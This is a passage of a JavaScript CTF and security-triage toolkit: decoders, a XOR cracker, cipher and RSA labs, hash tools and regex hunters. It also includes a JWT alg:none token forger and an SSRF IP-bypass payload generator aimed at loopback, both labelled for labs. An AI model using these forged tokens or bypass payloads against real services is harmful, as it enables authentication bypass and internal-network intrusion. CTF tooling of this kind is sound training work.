/* AMRajput.sec - CTF Toolkit & SOC Triage Arsenal (23 Offline Modules) | UTF-8 */
(function () {
  "use strict";

  var C = window.CTFCore;
  if (!C) return;
  var esc = C.escHtml;

  function btnCopy(txt, label) {
    return '<button type="button" class="tk-btn" data-copy-val="' + esc(txt) + '" data-copy-lbl="' + esc(label || "") + '">Copy</button>';
  }
  function bindCopies(root) {
    root.querySelectorAll("[data-copy-val]").forEach(function (b) {
      b.addEventListener("click", function () {
        C.copy(b.getAttribute("data-copy-val"), b.getAttribute("data-copy-lbl") || undefined);
      });
    });
  }

  /* ---------- 01. Magic v3.2 ---------- */
  function renderMagic(el) {
    if (window.MagicV3 && window.MagicV3.mount) {
      window.MagicV3.mount(el);
    } else {
      el.innerHTML = '<h2>01. 36-Layer Magic Auto-Decoder</h2><div class="tk-card tk-card-bad">MagicV3 engine failed to load. Check <code>js/magic-v3.js</code>.</div>';
    }
  }

  /* ---------- 02. Codec Workbench (19 Formats) ---------- */
  function renderCodec(el) {
    var opts = C.CODECS.map(function (c) { return '<option value="' + esc(c.id) + '">' + esc(c.name) + '</option>'; }).join("");
    el.innerHTML =
      '<h2>02. Codec Workbench (19 Formats)</h2>' +
      '<p class="tk-sub">Encode or decode individual formats cleanly. Swap output back to input to build custom manual chains.</p>' +
      '<label class="tk-label" for="cd-in">Input</label>' +
      '<textarea id="cd-in" class="tk-textarea" placeholder="Enter plaintext or encoded data…"></textarea>' +
      '<div class="tk-row" style="margin-top:0.75rem;">' +
        '<div><label class="tk-label" for="cd-fmt">Format</label><select id="cd-fmt" class="tk-select">' + opts + '</select></div>' +
        '<div><label class="tk-label">Action</label><div class="tk-actions" style="margin:0;">' +
          '<button type="button" class="tk-btn tk-btn-primary" id="cd-enc">Encode →</button>' +
          '<button type="button" class="tk-btn tk-btn-primary" id="cd-dec">← Decode</button>' +
          '<button type="button" class="tk-btn" id="cd-swap">Swap ⇄</button>' +
          '<button type="button" class="tk-btn" id="cd-copy">Copy Out</button>' +
        '</div></div>' +
      '</div>' +
      '<label class="tk-label" for="cd-out">Output</label>' +
      '<textarea id="cd-out" class="tk-textarea" readonly placeholder="Result appears here…"></textarea>' +
      '<div id="cd-err" class="small" style="color:var(--danger);margin-top:0.4rem;"></div>';

    var inp = el.querySelector("#cd-in"), out = el.querySelector("#cd-out"), fmt = el.querySelector("#cd-fmt"), err = el.querySelector("#cd-err");
    function run(mode) {
      err.textContent = "";
      var codec = C.CODECS.find(function (x) { return x.id === fmt.value; });
      if (!codec) return;
      try { out.value = mode === "enc" ? codec.enc(inp.value) : codec.dec(inp.value); }
      catch (e) { err.textContent = "Error: " + e.message; }
    }
    el.querySelector("#cd-enc").addEventListener("click", function () { run("enc"); });
    el.querySelector("#cd-dec").addEventListener("click", function () { run("dec"); });
    el.querySelector("#cd-swap").addEventListener("click", function () { var t = inp.value; inp.value = out.value; out.value = t; });
    el.querySelector("#cd-copy").addEventListener("click", function () { C.copy(out.value, "output"); });
  }

  /* ---------- 03. File Drop Triage ---------- */
  function renderFile(el) {
    el.innerHTML =
      '<h2>03. File Drop Triage</h2>' +
      '<p class="tk-sub">Drop any CTF binary, pcap, image, or log (analyzed 100% in memory — never uploaded). Inspects magic bytes, MD5/SHA-256, entropy, hex header, strings, and flag patterns.</p>' +
      '<div id="fd-drop" class="tk-drop" tabindex="0">Drop a file here or click to browse<input id="fd-inp" type="file" style="display:none;" /></div>' +
      '<div id="fd-out" style="margin-top:0.85rem;"></div>';

    var drop = el.querySelector("#fd-drop"), inp = el.querySelector("#fd-inp"), out = el.querySelector("#fd-out");
    async function analyze(file) {
      if (!file) return;
      var buf = await file.arrayBuffer();
      var bytes = new Uint8Array(buf);
      var magic = C.detectMagicBytes(bytes);
      var ent = C.shannonEntropy(bytes);
      var hashes = await C.hashAll(bytes);
      var headHex = C.bytesToHex(bytes.slice(0, 64), " ");
      // Extract ASCII strings len >= 5 (first 600 KB)
      var limit = Math.min(bytes.length, 600000), cur = "", strs = [];
      for (var i = 0; i < limit; i++) {
        var b = bytes[i];
        if (b >= 32 && b <= 126) cur += String.fromCharCode(b);
        else { if (cur.length >= 5) strs.push(cur); cur = ""; }
      }
      if (cur.length >= 5) strs.push(cur);
      var flagRe = /\b(?:flag|ctf|amrajput|blackstroke|picoctf|htb|thm|pcc|hhctf|dpch|secleaf)\{[^{}\r\n]{2,120}\}/gi;
      var flagHits = strs.join("\n").match(flagRe) || [];

      out.innerHTML =
        '<div class="tk-card">' +
          '<table class="tk-table">' +
            '<tr><th>Filename</th><td>' + esc(file.name) + '</td></tr>' +
            '<tr><th>Size</th><td>' + bytes.length.toLocaleString() + ' bytes</td></tr>' +
            '<tr><th>Magic Signature</th><td>' + (magic.length ? esc(magic.join(", ")) : "Unknown / Plaintext") + '</td></tr>' +
            '<tr><th>Entropy</th><td>' + ent.toFixed(3) + ' / 8.0 ' + (ent > 7.4 ? '<span style="color:var(--amber);">(High — possibly packed/encrypted/compressed)</span>' : '') + '</td></tr>' +
            '<tr><th>CRC32</th><td>' + esc(hashes.crc32) + '</td></tr>' +
            '<tr><th>MD5</th><td>' + esc(hashes.md5) + ' ' + btnCopy(hashes.md5, "MD5") + '</td></tr>' +
            '<tr><th>SHA-256</th><td>' + esc(hashes.sha256) + ' ' + btnCopy(hashes.sha256, "SHA-256") + '</td></tr>' +
          '</table>' +
        '</div>' +
        (flagHits.length ? '<div class="tk-card tk-card-hit"><strong>Potential Flag Hits:</strong><pre class="tk-out" style="margin-top:0.4rem;">' + esc(Array.from(new Set(flagHits)).join("\n")) + '</pre></div>' : '') +
        '<div class="tk-card"><div class="tk-label">First 64 Bytes (Hex)</div><pre class="tk-out">' + esc(headHex) + '</pre></div>' +
        '<div class="tk-card"><div class="tk-label">Extracted ASCII Strings (first 120, len ≥ 5)</div><pre class="tk-out">' + esc(strs.slice(0, 120).join("\n") || "(none)") + '</pre></div>';
      bindCopies(out);
    }
    drop.addEventListener("click", function () { inp.click(); });
    inp.addEventListener("change", function () { if (inp.files[0]) analyze(inp.files[0]); });
    drop.addEventListener("dragover", function (e) { e.preventDefault(); drop.classList.add("drag"); });
    drop.addEventListener("dragleave", function () { drop.classList.remove("drag"); });
    drop.addEventListener("drop", function (e) { e.preventDefault(); drop.classList.remove("drag"); if (e.dataTransfer.files[0]) analyze(e.dataTransfer.files[0]); });
  }

  /* ---------- 04. Regex Flag Hunter ---------- */
  function renderRegex(el) {
    var PRESETS = [
      ["Flags", "\\b[A-Za-z][A-Za-z0-9_]{1,20}\\{[^\\}\\r\\n]{2,140}\\}"],
      ["IPv4", "\\b(?:(?:25[0-5]|2[0-4]\\d|1?\\d?\\d)\\.){3}(?:25[0-5]|2[0-4]\\d|1?\\d?\\d)\\b"],
      ["URLs", "https?://[^\\s\"'<>]+"],
      ["Emails", "[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,}"],
      ["JWTs", "eyJ[A-Za-z0-9_-]+\\.[A-Za-z0-9_-]+\\.[A-Za-z0-9_-]*"],
      ["MD5 (32 hex)", "\\b[a-fA-F0-9]{32}\\b"],
      ["SHA-256 (64 hex)", "\\b[a-fA-F0-9]{64}\\b"],
      ["AWS Key", "AKIA[0-9A-Z]{16}"],
      ["Base64 Blobs", "(?:[A-Za-z0-9+/]{16,}={0,2})"]
    ];
    el.innerHTML =
      '<h2>04. Regex Flag Hunter</h2>' +
      '<p class="tk-sub">Hunt flags, IPs, URLs, JWTs, hashes, or AWS keys inside messy logs, dumps, or source files.</p>' +
      '<div class="tk-actions" style="margin-top:0;">' + PRESETS.map(function (p, i) { return '<button type="button" class="tk-btn" data-rx="' + i + '">' + esc(p[0]) + '</button>'; }).join("") + '</div>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="rx-pat">Regex Pattern</label><input id="rx-pat" class="tk-input" value="' + esc(PRESETS[0][1]) + '" /></div>' +
        '<div style="max-width:120px;"><label class="tk-label" for="rx-flags">Flags</label><input id="rx-flags" class="tk-input" value="gi" /></div>' +
      '</div>' +
      '<label class="tk-label" for="rx-in">Target Text / Dump</label>' +
      '<textarea id="rx-in" class="tk-textarea" placeholder="Paste logs, HTML, JS bundle, or extracted strings…"></textarea>' +
      '<div class="tk-actions"><button type="button" class="tk-btn tk-btn-primary" id="rx-go">Scan</button><button type="button" class="tk-btn" id="rx-copy">Copy Unique Matches</button></div>' +
      '<pre id="rx-out" class="tk-out">Matches will appear here.</pre>';

    var last = "";
    function scan() {
      var pat = el.querySelector("#rx-pat").value, fl = el.querySelector("#rx-flags").value || "g";
      if (fl.indexOf("g") === -1) fl += "g";
      try {
        var re = new RegExp(pat, fl);
        var hits = el.querySelector("#rx-in").value.match(re) || [];
        var uniq = Array.from(new Set(hits));
        last = uniq.join("\n");
        el.querySelector("#rx-out").textContent = uniq.length ? (uniq.length + " unique match(es) (" + hits.length + " total):\n\n" + last) : "No matches found.";
      } catch (e) {
        el.querySelector("#rx-out").textContent = "Invalid regex: " + e.message;
      }
    }
    el.querySelectorAll("[data-rx]").forEach(function (b) {
      b.addEventListener("click", function () { el.querySelector("#rx-pat").value = PRESETS[+b.getAttribute("data-rx")][1]; scan(); });
    });
    el.querySelector("#rx-go").addEventListener("click", scan);
    el.querySelector("#rx-copy").addEventListener("click", function () { C.copy(last, "matches"); });
  }

  /* ---------- 05. XOR Lab & Single-Byte Cracker ---------- */
  function renderXor(el) {
    el.innerHTML =
      '<h2>05. XOR Lab &amp; Single-Byte Cracker</h2>' +
      '<p class="tk-sub">XOR plaintext/hex with a repeating ASCII or hex key, OR brute-force all 256 single-byte keys ranked by English score.</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="xr-mode">Input Type</label><select id="xr-mode" class="tk-select"><option value="hex">Hex bytes</option><option value="ascii">ASCII text</option></select></div>' +
        '<div><label class="tk-label" for="xr-key">Key (ASCII or 0xHEX)</label><input id="xr-key" class="tk-input" placeholder="e.g. secret or 0x42" /></div>' +
      '</div>' +
      '<label class="tk-label" for="xr-in">Input</label>' +
      '<textarea id="xr-in" class="tk-textarea" placeholder="e.g. 24 28 37 04 0f 15 10 11"></textarea>' +
      '<div class="tk-actions">' +
        '<button type="button" class="tk-btn tk-btn-primary" id="xr-run">Apply Key</button>' +
        '<button type="button" class="tk-btn tk-btn-primary" id="xr-brute">Brute Single-Byte (0x00–0xFF)</button>' +
      '</div>' +
      '<div id="xr-out"></div>';

    function getBytes() {
      var mode = el.querySelector("#xr-mode").value, raw = el.querySelector("#xr-in").value;
      return mode === "hex" ? C.hexToBytes(raw) : C.strToBytes(raw);
    }
    el.querySelector("#xr-run").addEventListener("click", function () {
      var data = getBytes(), kRaw = el.querySelector("#xr-key").value.trim();
      var kb = /^0x[0-9a-f]+$/i.test(kRaw) ? C.hexToBytes(kRaw) : C.strToBytes(kRaw);
      if (!kb.length) { el.querySelector("#xr-out").innerHTML = '<div class="tk-card tk-card-bad">Enter a key.</div>'; return; }
      var out = new Uint8Array(data.length);
      for (var i = 0; i < data.length; i++) out[i] = data[i] ^ kb[i % kb.length];
      var txt = C.bytesToStr(out), hx = C.bytesToHex(out, " ");
      el.querySelector("#xr-out").innerHTML =
        '<div class="tk-card"><div class="tk-label">ASCII Output ' + btnCopy(txt, "ASCII") + '</div><pre class="tk-out">' + esc(txt) + '</pre></div>' +
        '<div class="tk-card"><div class="tk-label">Hex Output ' + btnCopy(hx, "hex") + '</div><pre class="tk-out">' + esc(hx) + '</pre></div>';
      bindCopies(el.querySelector("#xr-out"));
    });
    el.querySelector("#xr-brute").addEventListener("click", function () {
      var data = getBytes();
      if (!data.length) return;
      var rows = [];
      for (var k = 0; k < 256; k++) {
        var o = new Uint8Array(data.length);
        for (var i = 0; i < data.length; i++) o[i] = data[i] ^ k;
        var s = C.bytesToStr(o);
        rows.push({ k: k, s: s, sc: C.englishScore(s) });
      }
      rows.sort(function (a, b) { return b.sc - a.sc; });
      el.querySelector("#xr-out").innerHTML = '<div class="tk-card"><table class="tk-table"><tr><th>Key</th><th>Score</th><th>Decoded Preview</th></tr>' +
        rows.slice(0, 12).map(function (r) {
          return '<tr><td>0x' + r.k.toString(16).padStart(2, "0") + (r.k >= 32 && r.k <= 126 ? " ('" + esc(String.fromCharCode(r.k)) + "')" : "") + '</td><td>' + r.sc.toFixed(2) + '</td><td class="mono">' + esc(r.s.slice(0, 140)) + '</td></tr>';
        }).join("") + '</table></div>';
    });
  }

  /* ---------- 06. Classical Cipher Suite ---------- */
  function renderClassic(el) {
    el.innerHTML =
      '<h2>06. Classical Cipher Suite</h2>' +
      '<p class="tk-sub">Brute-force Caesar (all 26 shifts), Vigenère, Rail Fence (2–10 rails), Atbash, and ROT47.</p>' +
      '<label class="tk-label" for="cl-in">Ciphertext / Plaintext</label>' +
      '<textarea id="cl-in" class="tk-textarea" placeholder="Paste ciphertext…"></textarea>' +
      '<div class="tk-row" style="margin-top:0.7rem;">' +
        '<div><label class="tk-label" for="cl-key">Vigenère Key</label><input id="cl-key" class="tk-input" value="KEY" /></div>' +
        '<div><label class="tk-label" for="cl-rails">Rail Fence Rails</label><input id="cl-rails" type="number" class="tk-input" min="2" max="15" value="3" /></div>' +
      '</div>' +
      '<div class="tk-actions">' +
        '<button type="button" class="tk-btn tk-btn-primary" id="cl-caesar">Caesar Brute (26)</button>' +
        '<button type="button" class="tk-btn" id="cl-vig-dec">Vigenère Decode</button>' +
        '<button type="button" class="tk-btn" id="cl-vig-enc">Vigenère Encode</button>' +
        '<button type="button" class="tk-btn" id="cl-rail">Rail Fence Decode</button>' +
        '<button type="button" class="tk-btn" id="cl-atb">Atbash</button>' +
        '<button type="button" class="tk-btn" id="cl-r47">ROT47</button>' +
      '</div>' +
      '<div id="cl-out"></div>';

    var out = el.querySelector("#cl-out");
    function get() { return el.querySelector("#cl-in").value; }
    el.querySelector("#cl-caesar").addEventListener("click", function () {
      var s = get(), rows = [];
      for (var k = 0; k < 26; k++) {
        var dec = C.caesar(s, k);
        rows.push({ k: k, dec: dec, sc: C.englishScore(dec) });
      }
      rows.sort(function (a, b) { return b.sc - a.sc; });
      out.innerHTML = '<div class="tk-card"><table class="tk-table"><tr><th>Shift (+)</th><th>Score</th><th>Result</th></tr>' +
        rows.map(function (r) { return '<tr><td>+' + r.k + '</td><td>' + r.sc.toFixed(2) + '</td><td>' + esc(r.dec) + '</td></tr>'; }).join("") + '</table></div>';
    });
    el.querySelector("#cl-vig-dec").addEventListener("click", function () { out.innerHTML = '<pre class="tk-out">' + esc(C.vigenere(get(), el.querySelector("#cl-key").value, true)) + '</pre>'; });
    el.querySelector("#cl-vig-enc").addEventListener("click", function () { out.innerHTML = '<pre class="tk-out">' + esc(C.vigenere(get(), el.querySelector("#cl-key").value, false)) + '</pre>'; });
    el.querySelector("#cl-rail").addEventListener("click", function () { out.innerHTML = '<pre class="tk-out">' + esc(C.railFenceDecode(get(), el.querySelector("#cl-rails").value)) + '</pre>'; });
    el.querySelector("#cl-atb").addEventListener("click", function () { out.innerHTML = '<pre class="tk-out">' + esc(C.atbash(get())) + '</pre>'; });
    el.querySelector("#cl-r47").addEventListener("click", function () { out.innerHTML = '<pre class="tk-out">' + esc(C.rot47(get())) + '</pre>'; });
  }

  /* ---------- 07. Mini-RSA Lab (BigInt) ---------- */
  function renderRsa(el) {
    el.innerHTML =
      '<h2>07. Mini-RSA Lab (BigInt)</h2>' +
      '<p class="tk-sub">Decrypt textbook RSA directly in browser using BigInt. Supply <code>p, q, e, c</code> — or leave <code>p, q</code> blank to run quick trial division / Fermat factoring on <code>n</code>.</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="rsa-n">n (modulus)</label><input id="rsa-n" class="tk-input" placeholder="optional if p & q set" /></div>' +
        '<div><label class="tk-label" for="rsa-e">e (exponent)</label><input id="rsa-e" class="tk-input" value="65537" /></div>' +
      '</div>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="rsa-p">p</label><input id="rsa-p" class="tk-input" placeholder="prime p" /></div>' +
        '<div><label class="tk-label" for="rsa-q">q</label><input id="rsa-q" class="tk-input" placeholder="prime q" /></div>' +
      '</div>' +
      '<label class="tk-label" for="rsa-c">c (ciphertext decimal)</label>' +
      '<textarea id="rsa-c" class="tk-textarea" style="min-height:74px;" placeholder="Enter decimal integer c…"></textarea>' +
      '<div class="tk-actions"><button type="button" class="tk-btn tk-btn-primary" id="rsa-go">Decrypt / Factor</button><button type="button" class="tk-btn" id="rsa-demo">Load Demo</button></div>' +
      '<pre id="rsa-out" class="tk-out">Result appears here.</pre>';

    el.querySelector("#rsa-demo").addEventListener("click", function () {
      el.querySelector("#rsa-p").value = "1000000007";
      el.querySelector("#rsa-q").value = "1000000009";
      el.querySelector("#rsa-e").value = "65537";
      el.querySelector("#rsa-n").value = "";
      var n = 1000000007n * 1000000009n, m = 0x464c4147n; // "FLAG"
      el.querySelector("#rsa-c").value = C.modPow(m, 65537n, n).toString();
    });
    el.querySelector("#rsa-go").addEventListener("click", function () {
      var out = el.querySelector("#rsa-out");
      try {
        var e = BigInt(el.querySelector("#rsa-e").value.trim() || "65537");
        var pS = el.querySelector("#rsa-p").value.trim(), qS = el.querySelector("#rsa-q").value.trim();
        var nS = el.querySelector("#rsa-n").value.trim(), cS = el.querySelector("#rsa-c").value.trim();
        var p = pS ? BigInt(pS) : 0n, q = qS ? BigInt(qS) : 0n;
        var n = (p && q) ? p * q : BigInt(nS);
        if (!p || !q) {
          // Small trial division + Fermat
          for (var i = 2n; i <= 200000n; i++) {
            if (n % i === 0n) { p = i; q = n / i; break; }
          }
          if (!p) {
            var a = C.intSqrt(n); if (a * a < n) a += 1n;
            for (var k = 0; k < 200000; k++) {
              var b2 = a * a - n, b = C.intSqrt(b2);
              if (b * b === b2) { p = a - b; q = a + b; break; }
              a += 1n;
            }
          }
          if (!p || !q) throw new Error("Could not factor n within browser limit (200k steps). Supply p & q.");
        }
        var phi = (p - 1n) * (q - 1n);
        if (C.gcd(e, phi) !== 1n) throw new Error("gcd(e, phi) != 1");
        var d = C.modInv(e, phi);
        var txt = "p   = " + p + "\nq   = " + q + "\nn   = " + n + "\nphi = " + phi + "\nd   = " + d;
        if (cS) {
          var m = C.modPow(BigInt(cS), d, n);
          txt += "\n\nm (dec)  = " + m + "\nm (hex)  = 0x" + m.toString(16) + "\nm (text) = " + C.bigIntToText(m);
        }
        out.textContent = txt;
      } catch (err) {
        out.textContent = "RSA Error: " + err.message;
      }
    });
  }

  /* ---------- 08. Hash Lab & Identifier ---------- */
  function renderHash(el) {
    el.innerHTML =
      '<h2>08. Hash Lab &amp; Identifier</h2>' +
      '<p class="tk-sub">Compute CRC32, MD5, SHA-1, SHA-256, and SHA-512 live — or paste an unknown hash to detect algorithms and Hashcat modes.</p>' +
      '<label class="tk-label" for="hs-in">Text or Hash String</label>' +
      '<textarea id="hs-in" class="tk-textarea" placeholder="Type text to hash, or paste a hash to identify…"></textarea>' +
      '<div class="tk-actions"><button type="button" class="tk-btn tk-btn-primary" id="hs-go">Analyze</button></div>' +
      '<div id="hs-out"></div>';

    async function run() {
      var val = el.querySelector("#hs-in").value;
      var idHits = C.identifyHash(val);
      var h = await C.hashAll(val);
      var html = "";
      if (idHits.length) {
        html += '<div class="tk-card tk-card-hit"><strong>Identifier Matches:</strong><table class="tk-table">' +
          idHits.map(function (x) { return '<tr><td><strong>' + esc(x[0]) + '</strong></td><td>' + esc(x[1]) + '</td></tr>'; }).join("") + '</table></div>';
      }
      html += '<div class="tk-card"><table class="tk-table">' +
        [["CRC32", h.crc32], ["MD5", h.md5], ["SHA-1", h.sha1], ["SHA-256", h.sha256], ["SHA-512", h.sha512]].map(function (r) {
          return '<tr><th>' + r[0] + '</th><td class="mono" style="word-break:break-all;">' + esc(r[1]) + '</td><td>' + btnCopy(r[1], r[0]) + '</td></tr>';
        }).join("") + '</table></div>';
      el.querySelector("#hs-out").innerHTML = html;
      bindCopies(el.querySelector("#hs-out"));
    }
    el.querySelector("#hs-go").addEventListener("click", run);
    el.querySelector("#hs-in").addEventListener("input", run);
    run();
  }

  /* ---------- 09. Frequency Analysis & IoC ---------- */
  function renderFreq(el) {
    el.innerHTML =
      '<h2>09. Frequency Analysis &amp; IoC</h2>' +
      '<p class="tk-sub">Inspect letter distribution and Index of Coincidence (IoC ~0.067 = English / monoalphabetic; ~0.038 = random / polyalphabetic).</p>' +
      '<textarea id="fq-in" class="tk-textarea" placeholder="Paste ciphertext…"></textarea>' +
      '<div id="fq-out" style="margin-top:0.75rem;"></div>';

    function run() {
      var s = el.querySelector("#fq-in").value.toUpperCase().replace(/[^A-Z]/g, "");
      if (!s.length) { el.querySelector("#fq-out").innerHTML = ""; return; }
      var cnt = {};
      for (var i = 0; i < 26; i++) cnt[String.fromCharCode(65 + i)] = 0;
      for (var j = 0; j < s.length; j++) cnt[s[j]]++;
      var num = 0;
      Object.keys(cnt).forEach(function (k) { num += cnt[k] * (cnt[k] - 1); });
      var ioc = s.length > 1 ? num / (s.length * (s.length - 1)) : 0;
      var max = Math.max.apply(null, Object.keys(cnt).map(function (k) { return cnt[k]; })) || 1;
      var hint = ioc > 0.058 ? "Likely English / Monoalphabetic (Caesar / Substitution)" : (ioc > 0.044 ? "Possibly short-key Vigenère" : "Likely Polyalphabetic / Random / Encoded");
      var bars = Object.keys(cnt).sort(function (a, b) { return cnt[b] - cnt[a]; }).map(function (k) {
        var pct = (cnt[k] / s.length) * 100;
        return '<div class="tk-bar-row"><span>' + k + '</span><div class="tk-bar-track"><div class="tk-bar-fill" style="width:' + ((cnt[k] / max) * 100).toFixed(1) + '%"></div></div><span>' + cnt[k] + ' (' + pct.toFixed(1) + '%)</span></div>';
      }).join("");
      el.querySelector("#fq-out").innerHTML =
        '<div class="tk-card"><strong>Letters:</strong> ' + s.length + ' · <strong>IoC:</strong> <code>' + ioc.toFixed(4) + '</code> · <span class="muted">' + hint + '</span></div>' +
        '<div class="tk-card">' + bars + '</div>';
    }
    el.querySelector("#fq-in").addEventListener("input", run);
  }

  /* ---------- 10. JWT Inspector & Tamper ---------- */
  function renderJwt(el) {
    el.innerHTML =
      '<h2>10. JWT Inspector &amp; Tamper</h2>' +
      '<p class="tk-sub">Decode JWT header/payload offline, inspect timestamps (<code>exp</code>/<code>iat</code>), edit claims, and forge an unsigned <code>alg: "none"</code> token for lab testing.</p>' +
      '<textarea id="jw-in" class="tk-textarea" style="min-height:84px;" placeholder="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6InVzZXIifQ.sig"></textarea>' +
      '<div class="tk-actions">' +
        '<button type="button" class="tk-btn tk-btn-primary" id="jw-dec">Decode JWT</button>' +
        '<button type="button" class="tk-btn" id="jw-none">Forge alg:none</button>' +
      '</div>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label">Header (JSON)</label><textarea id="jw-hdr" class="tk-textarea"></textarea></div>' +
        '<div><label class="tk-label">Payload (JSON)</label><textarea id="jw-pay" class="tk-textarea"></textarea></div>' +
      '</div>' +
      '<div id="jw-out"></div>';

    function b64u(s) { return C.b64Encode(s).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, ""); }
    el.querySelector("#jw-dec").addEventListener("click", function () {
      var parts = el.querySelector("#jw-in").value.trim().split(".");
      var out = el.querySelector("#jw-out");
      if (parts.length < 2) { out.innerHTML = '<div class="tk-card tk-card-bad">Invalid JWT format.</div>'; return; }
      try {
        var hdr = JSON.parse(C.b64Decode(parts[0])), pay = JSON.parse(C.b64Decode(parts[1]));
        el.querySelector("#jw-hdr").value = JSON.stringify(hdr, null, 2);
        el.querySelector("#jw-pay").value = JSON.stringify(pay, null, 2);
        var notes = [];
        if (hdr.alg && hdr.alg.toLowerCase() === "none") notes.push("WARNING: alg=none accepted!");
        if (pay.exp) notes.push("exp: " + new Date(pay.exp * 1000).toISOString());
        if (pay.iat) notes.push("iat: " + new Date(pay.iat * 1000).toISOString());
        out.innerHTML = '<div class="tk-card"><strong>Signature:</strong> <code>' + esc(parts[2] || "(empty)") + '</code>' + (notes.length ? '<br><span class="muted small">' + esc(notes.join(" · ")) + '</span>' : '') + '</div>';
      } catch (e) { out.innerHTML = '<div class="tk-card tk-card-bad">Decode error: ' + esc(e.message) + '</div>'; }
    });
    el.querySelector("#jw-none").addEventListener("click", function () {
      try {
        var hdr = JSON.parse(el.querySelector("#jw-hdr").value || '{"typ":"JWT"}');
        hdr.alg = "none";
        var pay = JSON.parse(el.querySelector("#jw-pay").value || '{}');
        var forged = b64u(JSON.stringify(hdr)) + "." + b64u(JSON.stringify(pay)) + ".";
        el.querySelector("#jw-out").innerHTML = '<div class="tk-card tk-card-warn"><div class="tk-label">Unsigned alg:none Token ' + btnCopy(forged, "forged JWT") + '</div><pre class="tk-out">' + esc(forged) + '</pre></div>';
        bindCopies(el.querySelector("#jw-out"));
      } catch (e) { el.querySelector("#jw-out").innerHTML = '<div class="tk-card tk-card-bad">Invalid JSON: ' + esc(e.message) + '</div>'; }
    });
  }

  /* ---------- 11. SSRF IP Bypass Encoder ---------- */
  function renderSsrf(el) {
    el.innerHTML =
      '<h2>11. SSRF IP Bypass Encoder</h2>' +
      '<p class="tk-sub">Generate alternate IP representations for authorized web security labs &amp; CTFs.</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="ss-ip">IPv4 Address</label><input id="ss-ip" class="tk-input" value="127.0.0.1" /></div>' +
        '<div><label class="tk-label" for="ss-port">Port (optional)</label><input id="ss-port" class="tk-input" value="80" /></div>' +
      '</div>' +
      '<div class="tk-actions"><button type="button" class="tk-btn tk-btn-primary" id="ss-go">Generate Variants</button></div>' +
      '<div id="ss-out"></div>';

    function run() {
      var ip = el.querySelector("#ss-ip").value.trim(), port = el.querySelector("#ss-port").value.trim();
      var o = ip.split(".").map(Number);
      if (o.length !== 4 || o.some(function (n) { return isNaN(n) || n < 0 || n > 255; })) {
        el.querySelector("#ss-out").innerHTML = '<div class="tk-card tk-card-bad">Enter a valid IPv4 address.</div>'; return;
      }
      var dec = (((o[0] << 24) | (o[1] << 16) | (o[2] << 8) | o[3]) >>> 0);
      var suf = port ? ":" + port : "";
      var vars = [
        ["Decimal (DWORD)", "http://" + dec + suf],
        ["Hex (DWORD)", "http://0x" + dec.toString(16) + suf],
        ["Dotted Hex", "http://" + o.map(function (n) { return "0x" + n.toString(16).padStart(2, "0"); }).join(".") + suf],
        ["Dotted Octal", "http://" + o.map(function (n) { return "0" + n.toString(8).padStart(3, "0"); }).join(".") + suf],
        ["IPv6 Mapped", "http://[::ffff:" + ip + "]" + suf],
        ["IPv6 Short (loopback)", "http://[::]" + suf],
        ["Short Form", "http://" + o[0] + "." + ((o[1]<<16)|(o[2]<<8)|o[3]) + suf],
        ["nip.io DNS", "http://" + ip + ".nip.io" + suf],
        ["Enclosed Alphanumeric", "http://①②⑦.⓪.⓪.①" + suf + " (loopback demo)"]
      ];
      el.querySelector("#ss-out").innerHTML = '<div class="tk-card"><table class="tk-table"><tr><th>Encoding</th><th>Payload</th><th></th></tr>' +
        vars.map(function (v) { return '<tr><td>' + esc(v[0]) + '</td><td class="mono">' + esc(v[1]) + '</td><td>' + btnCopy(v[1].split(" ")[0], v[0]) + '</td></tr>'; }).join("") + '</table></div>';
      bindCopies(el.querySelector("#ss-out"));
    }
    el.querySelector("#ss-go").addEventListener("click", run);
    run();
  }

  /* ---------- 12. URL & Security Header Auditor ---------- */
  function renderUrlHdr(el) {
    el.innerHTML =
      '<h2>12. URL &amp; HTTP Header Auditor</h2>' +
      '<p class="tk-sub">Break down URL query parameters or audit pasted HTTP response headers for missing security headers.</p>' +
      '<label class="tk-label" for="uh-url">URL Parser</label>' +
      '<input id="uh-url" class="tk-input" placeholder="https://example.com/search?q=test&debug=1#top" />' +
      '<div class="tk-actions"><button type="button" class="tk-btn tk-btn-primary" id="uh-parse">Parse URL</button></div>' +
      '<div id="uh-uout"></div>' +
      '<label class="tk-label" for="uh-hdr" style="margin-top:1rem;">HTTP Response Headers</label>' +
      '<textarea id="uh-hdr" class="tk-textarea" placeholder="HTTP/1.1 200 OK&#10;Content-Type: text/html&#10;Server: nginx/1.18"></textarea>' +
      '<div class="tk-actions"><button type="button" class="tk-btn tk-btn-primary" id="uh-audit">Audit Headers</button></div>' +
      '<div id="uh-hout"></div>';

    el.querySelector("#uh-parse").addEventListener("click", function () {
      try {
        var u = new URL(el.querySelector("#uh-url").value.trim());
        var rows = [["Protocol", u.protocol], ["Host", u.host], ["Path", u.pathname], ["Hash", u.hash || "(none)"]];
        u.searchParams.forEach(function (v, k) { rows.push(["param: " + k, v]); });
        el.querySelector("#uh-uout").innerHTML = '<div class="tk-card"><table class="tk-table">' +
          rows.map(function (r) { return '<tr><th>' + esc(r[0]) + '</th><td>' + esc(r[1]) + '</td></tr>'; }).join("") + '</table></div>';
      } catch (e) { el.querySelector("#uh-uout").innerHTML = '<div class="tk-card tk-card-bad">Invalid URL. Include https://</div>'; }
    });
    el.querySelector("#uh-audit").addEventListener("click", function () {
      var raw = el.querySelector("#uh-hdr").value.toLowerCase();
      var checks = [
        ["strict-transport-security", "HSTS (forces HTTPS)"],
        ["content-security-policy", "CSP (mitigates XSS)"],
        ["x-frame-options", "Clickjacking protection"],
        ["x-content-type-options", "MIME-sniff protection (nosniff)"],
        ["referrer-policy", "Referrer leakage control"],
        ["permissions-policy", "Browser feature restrictions"]
      ];
      var rows = checks.map(function (c) {
        var ok = raw.indexOf(c[0] + ":") !== -1;
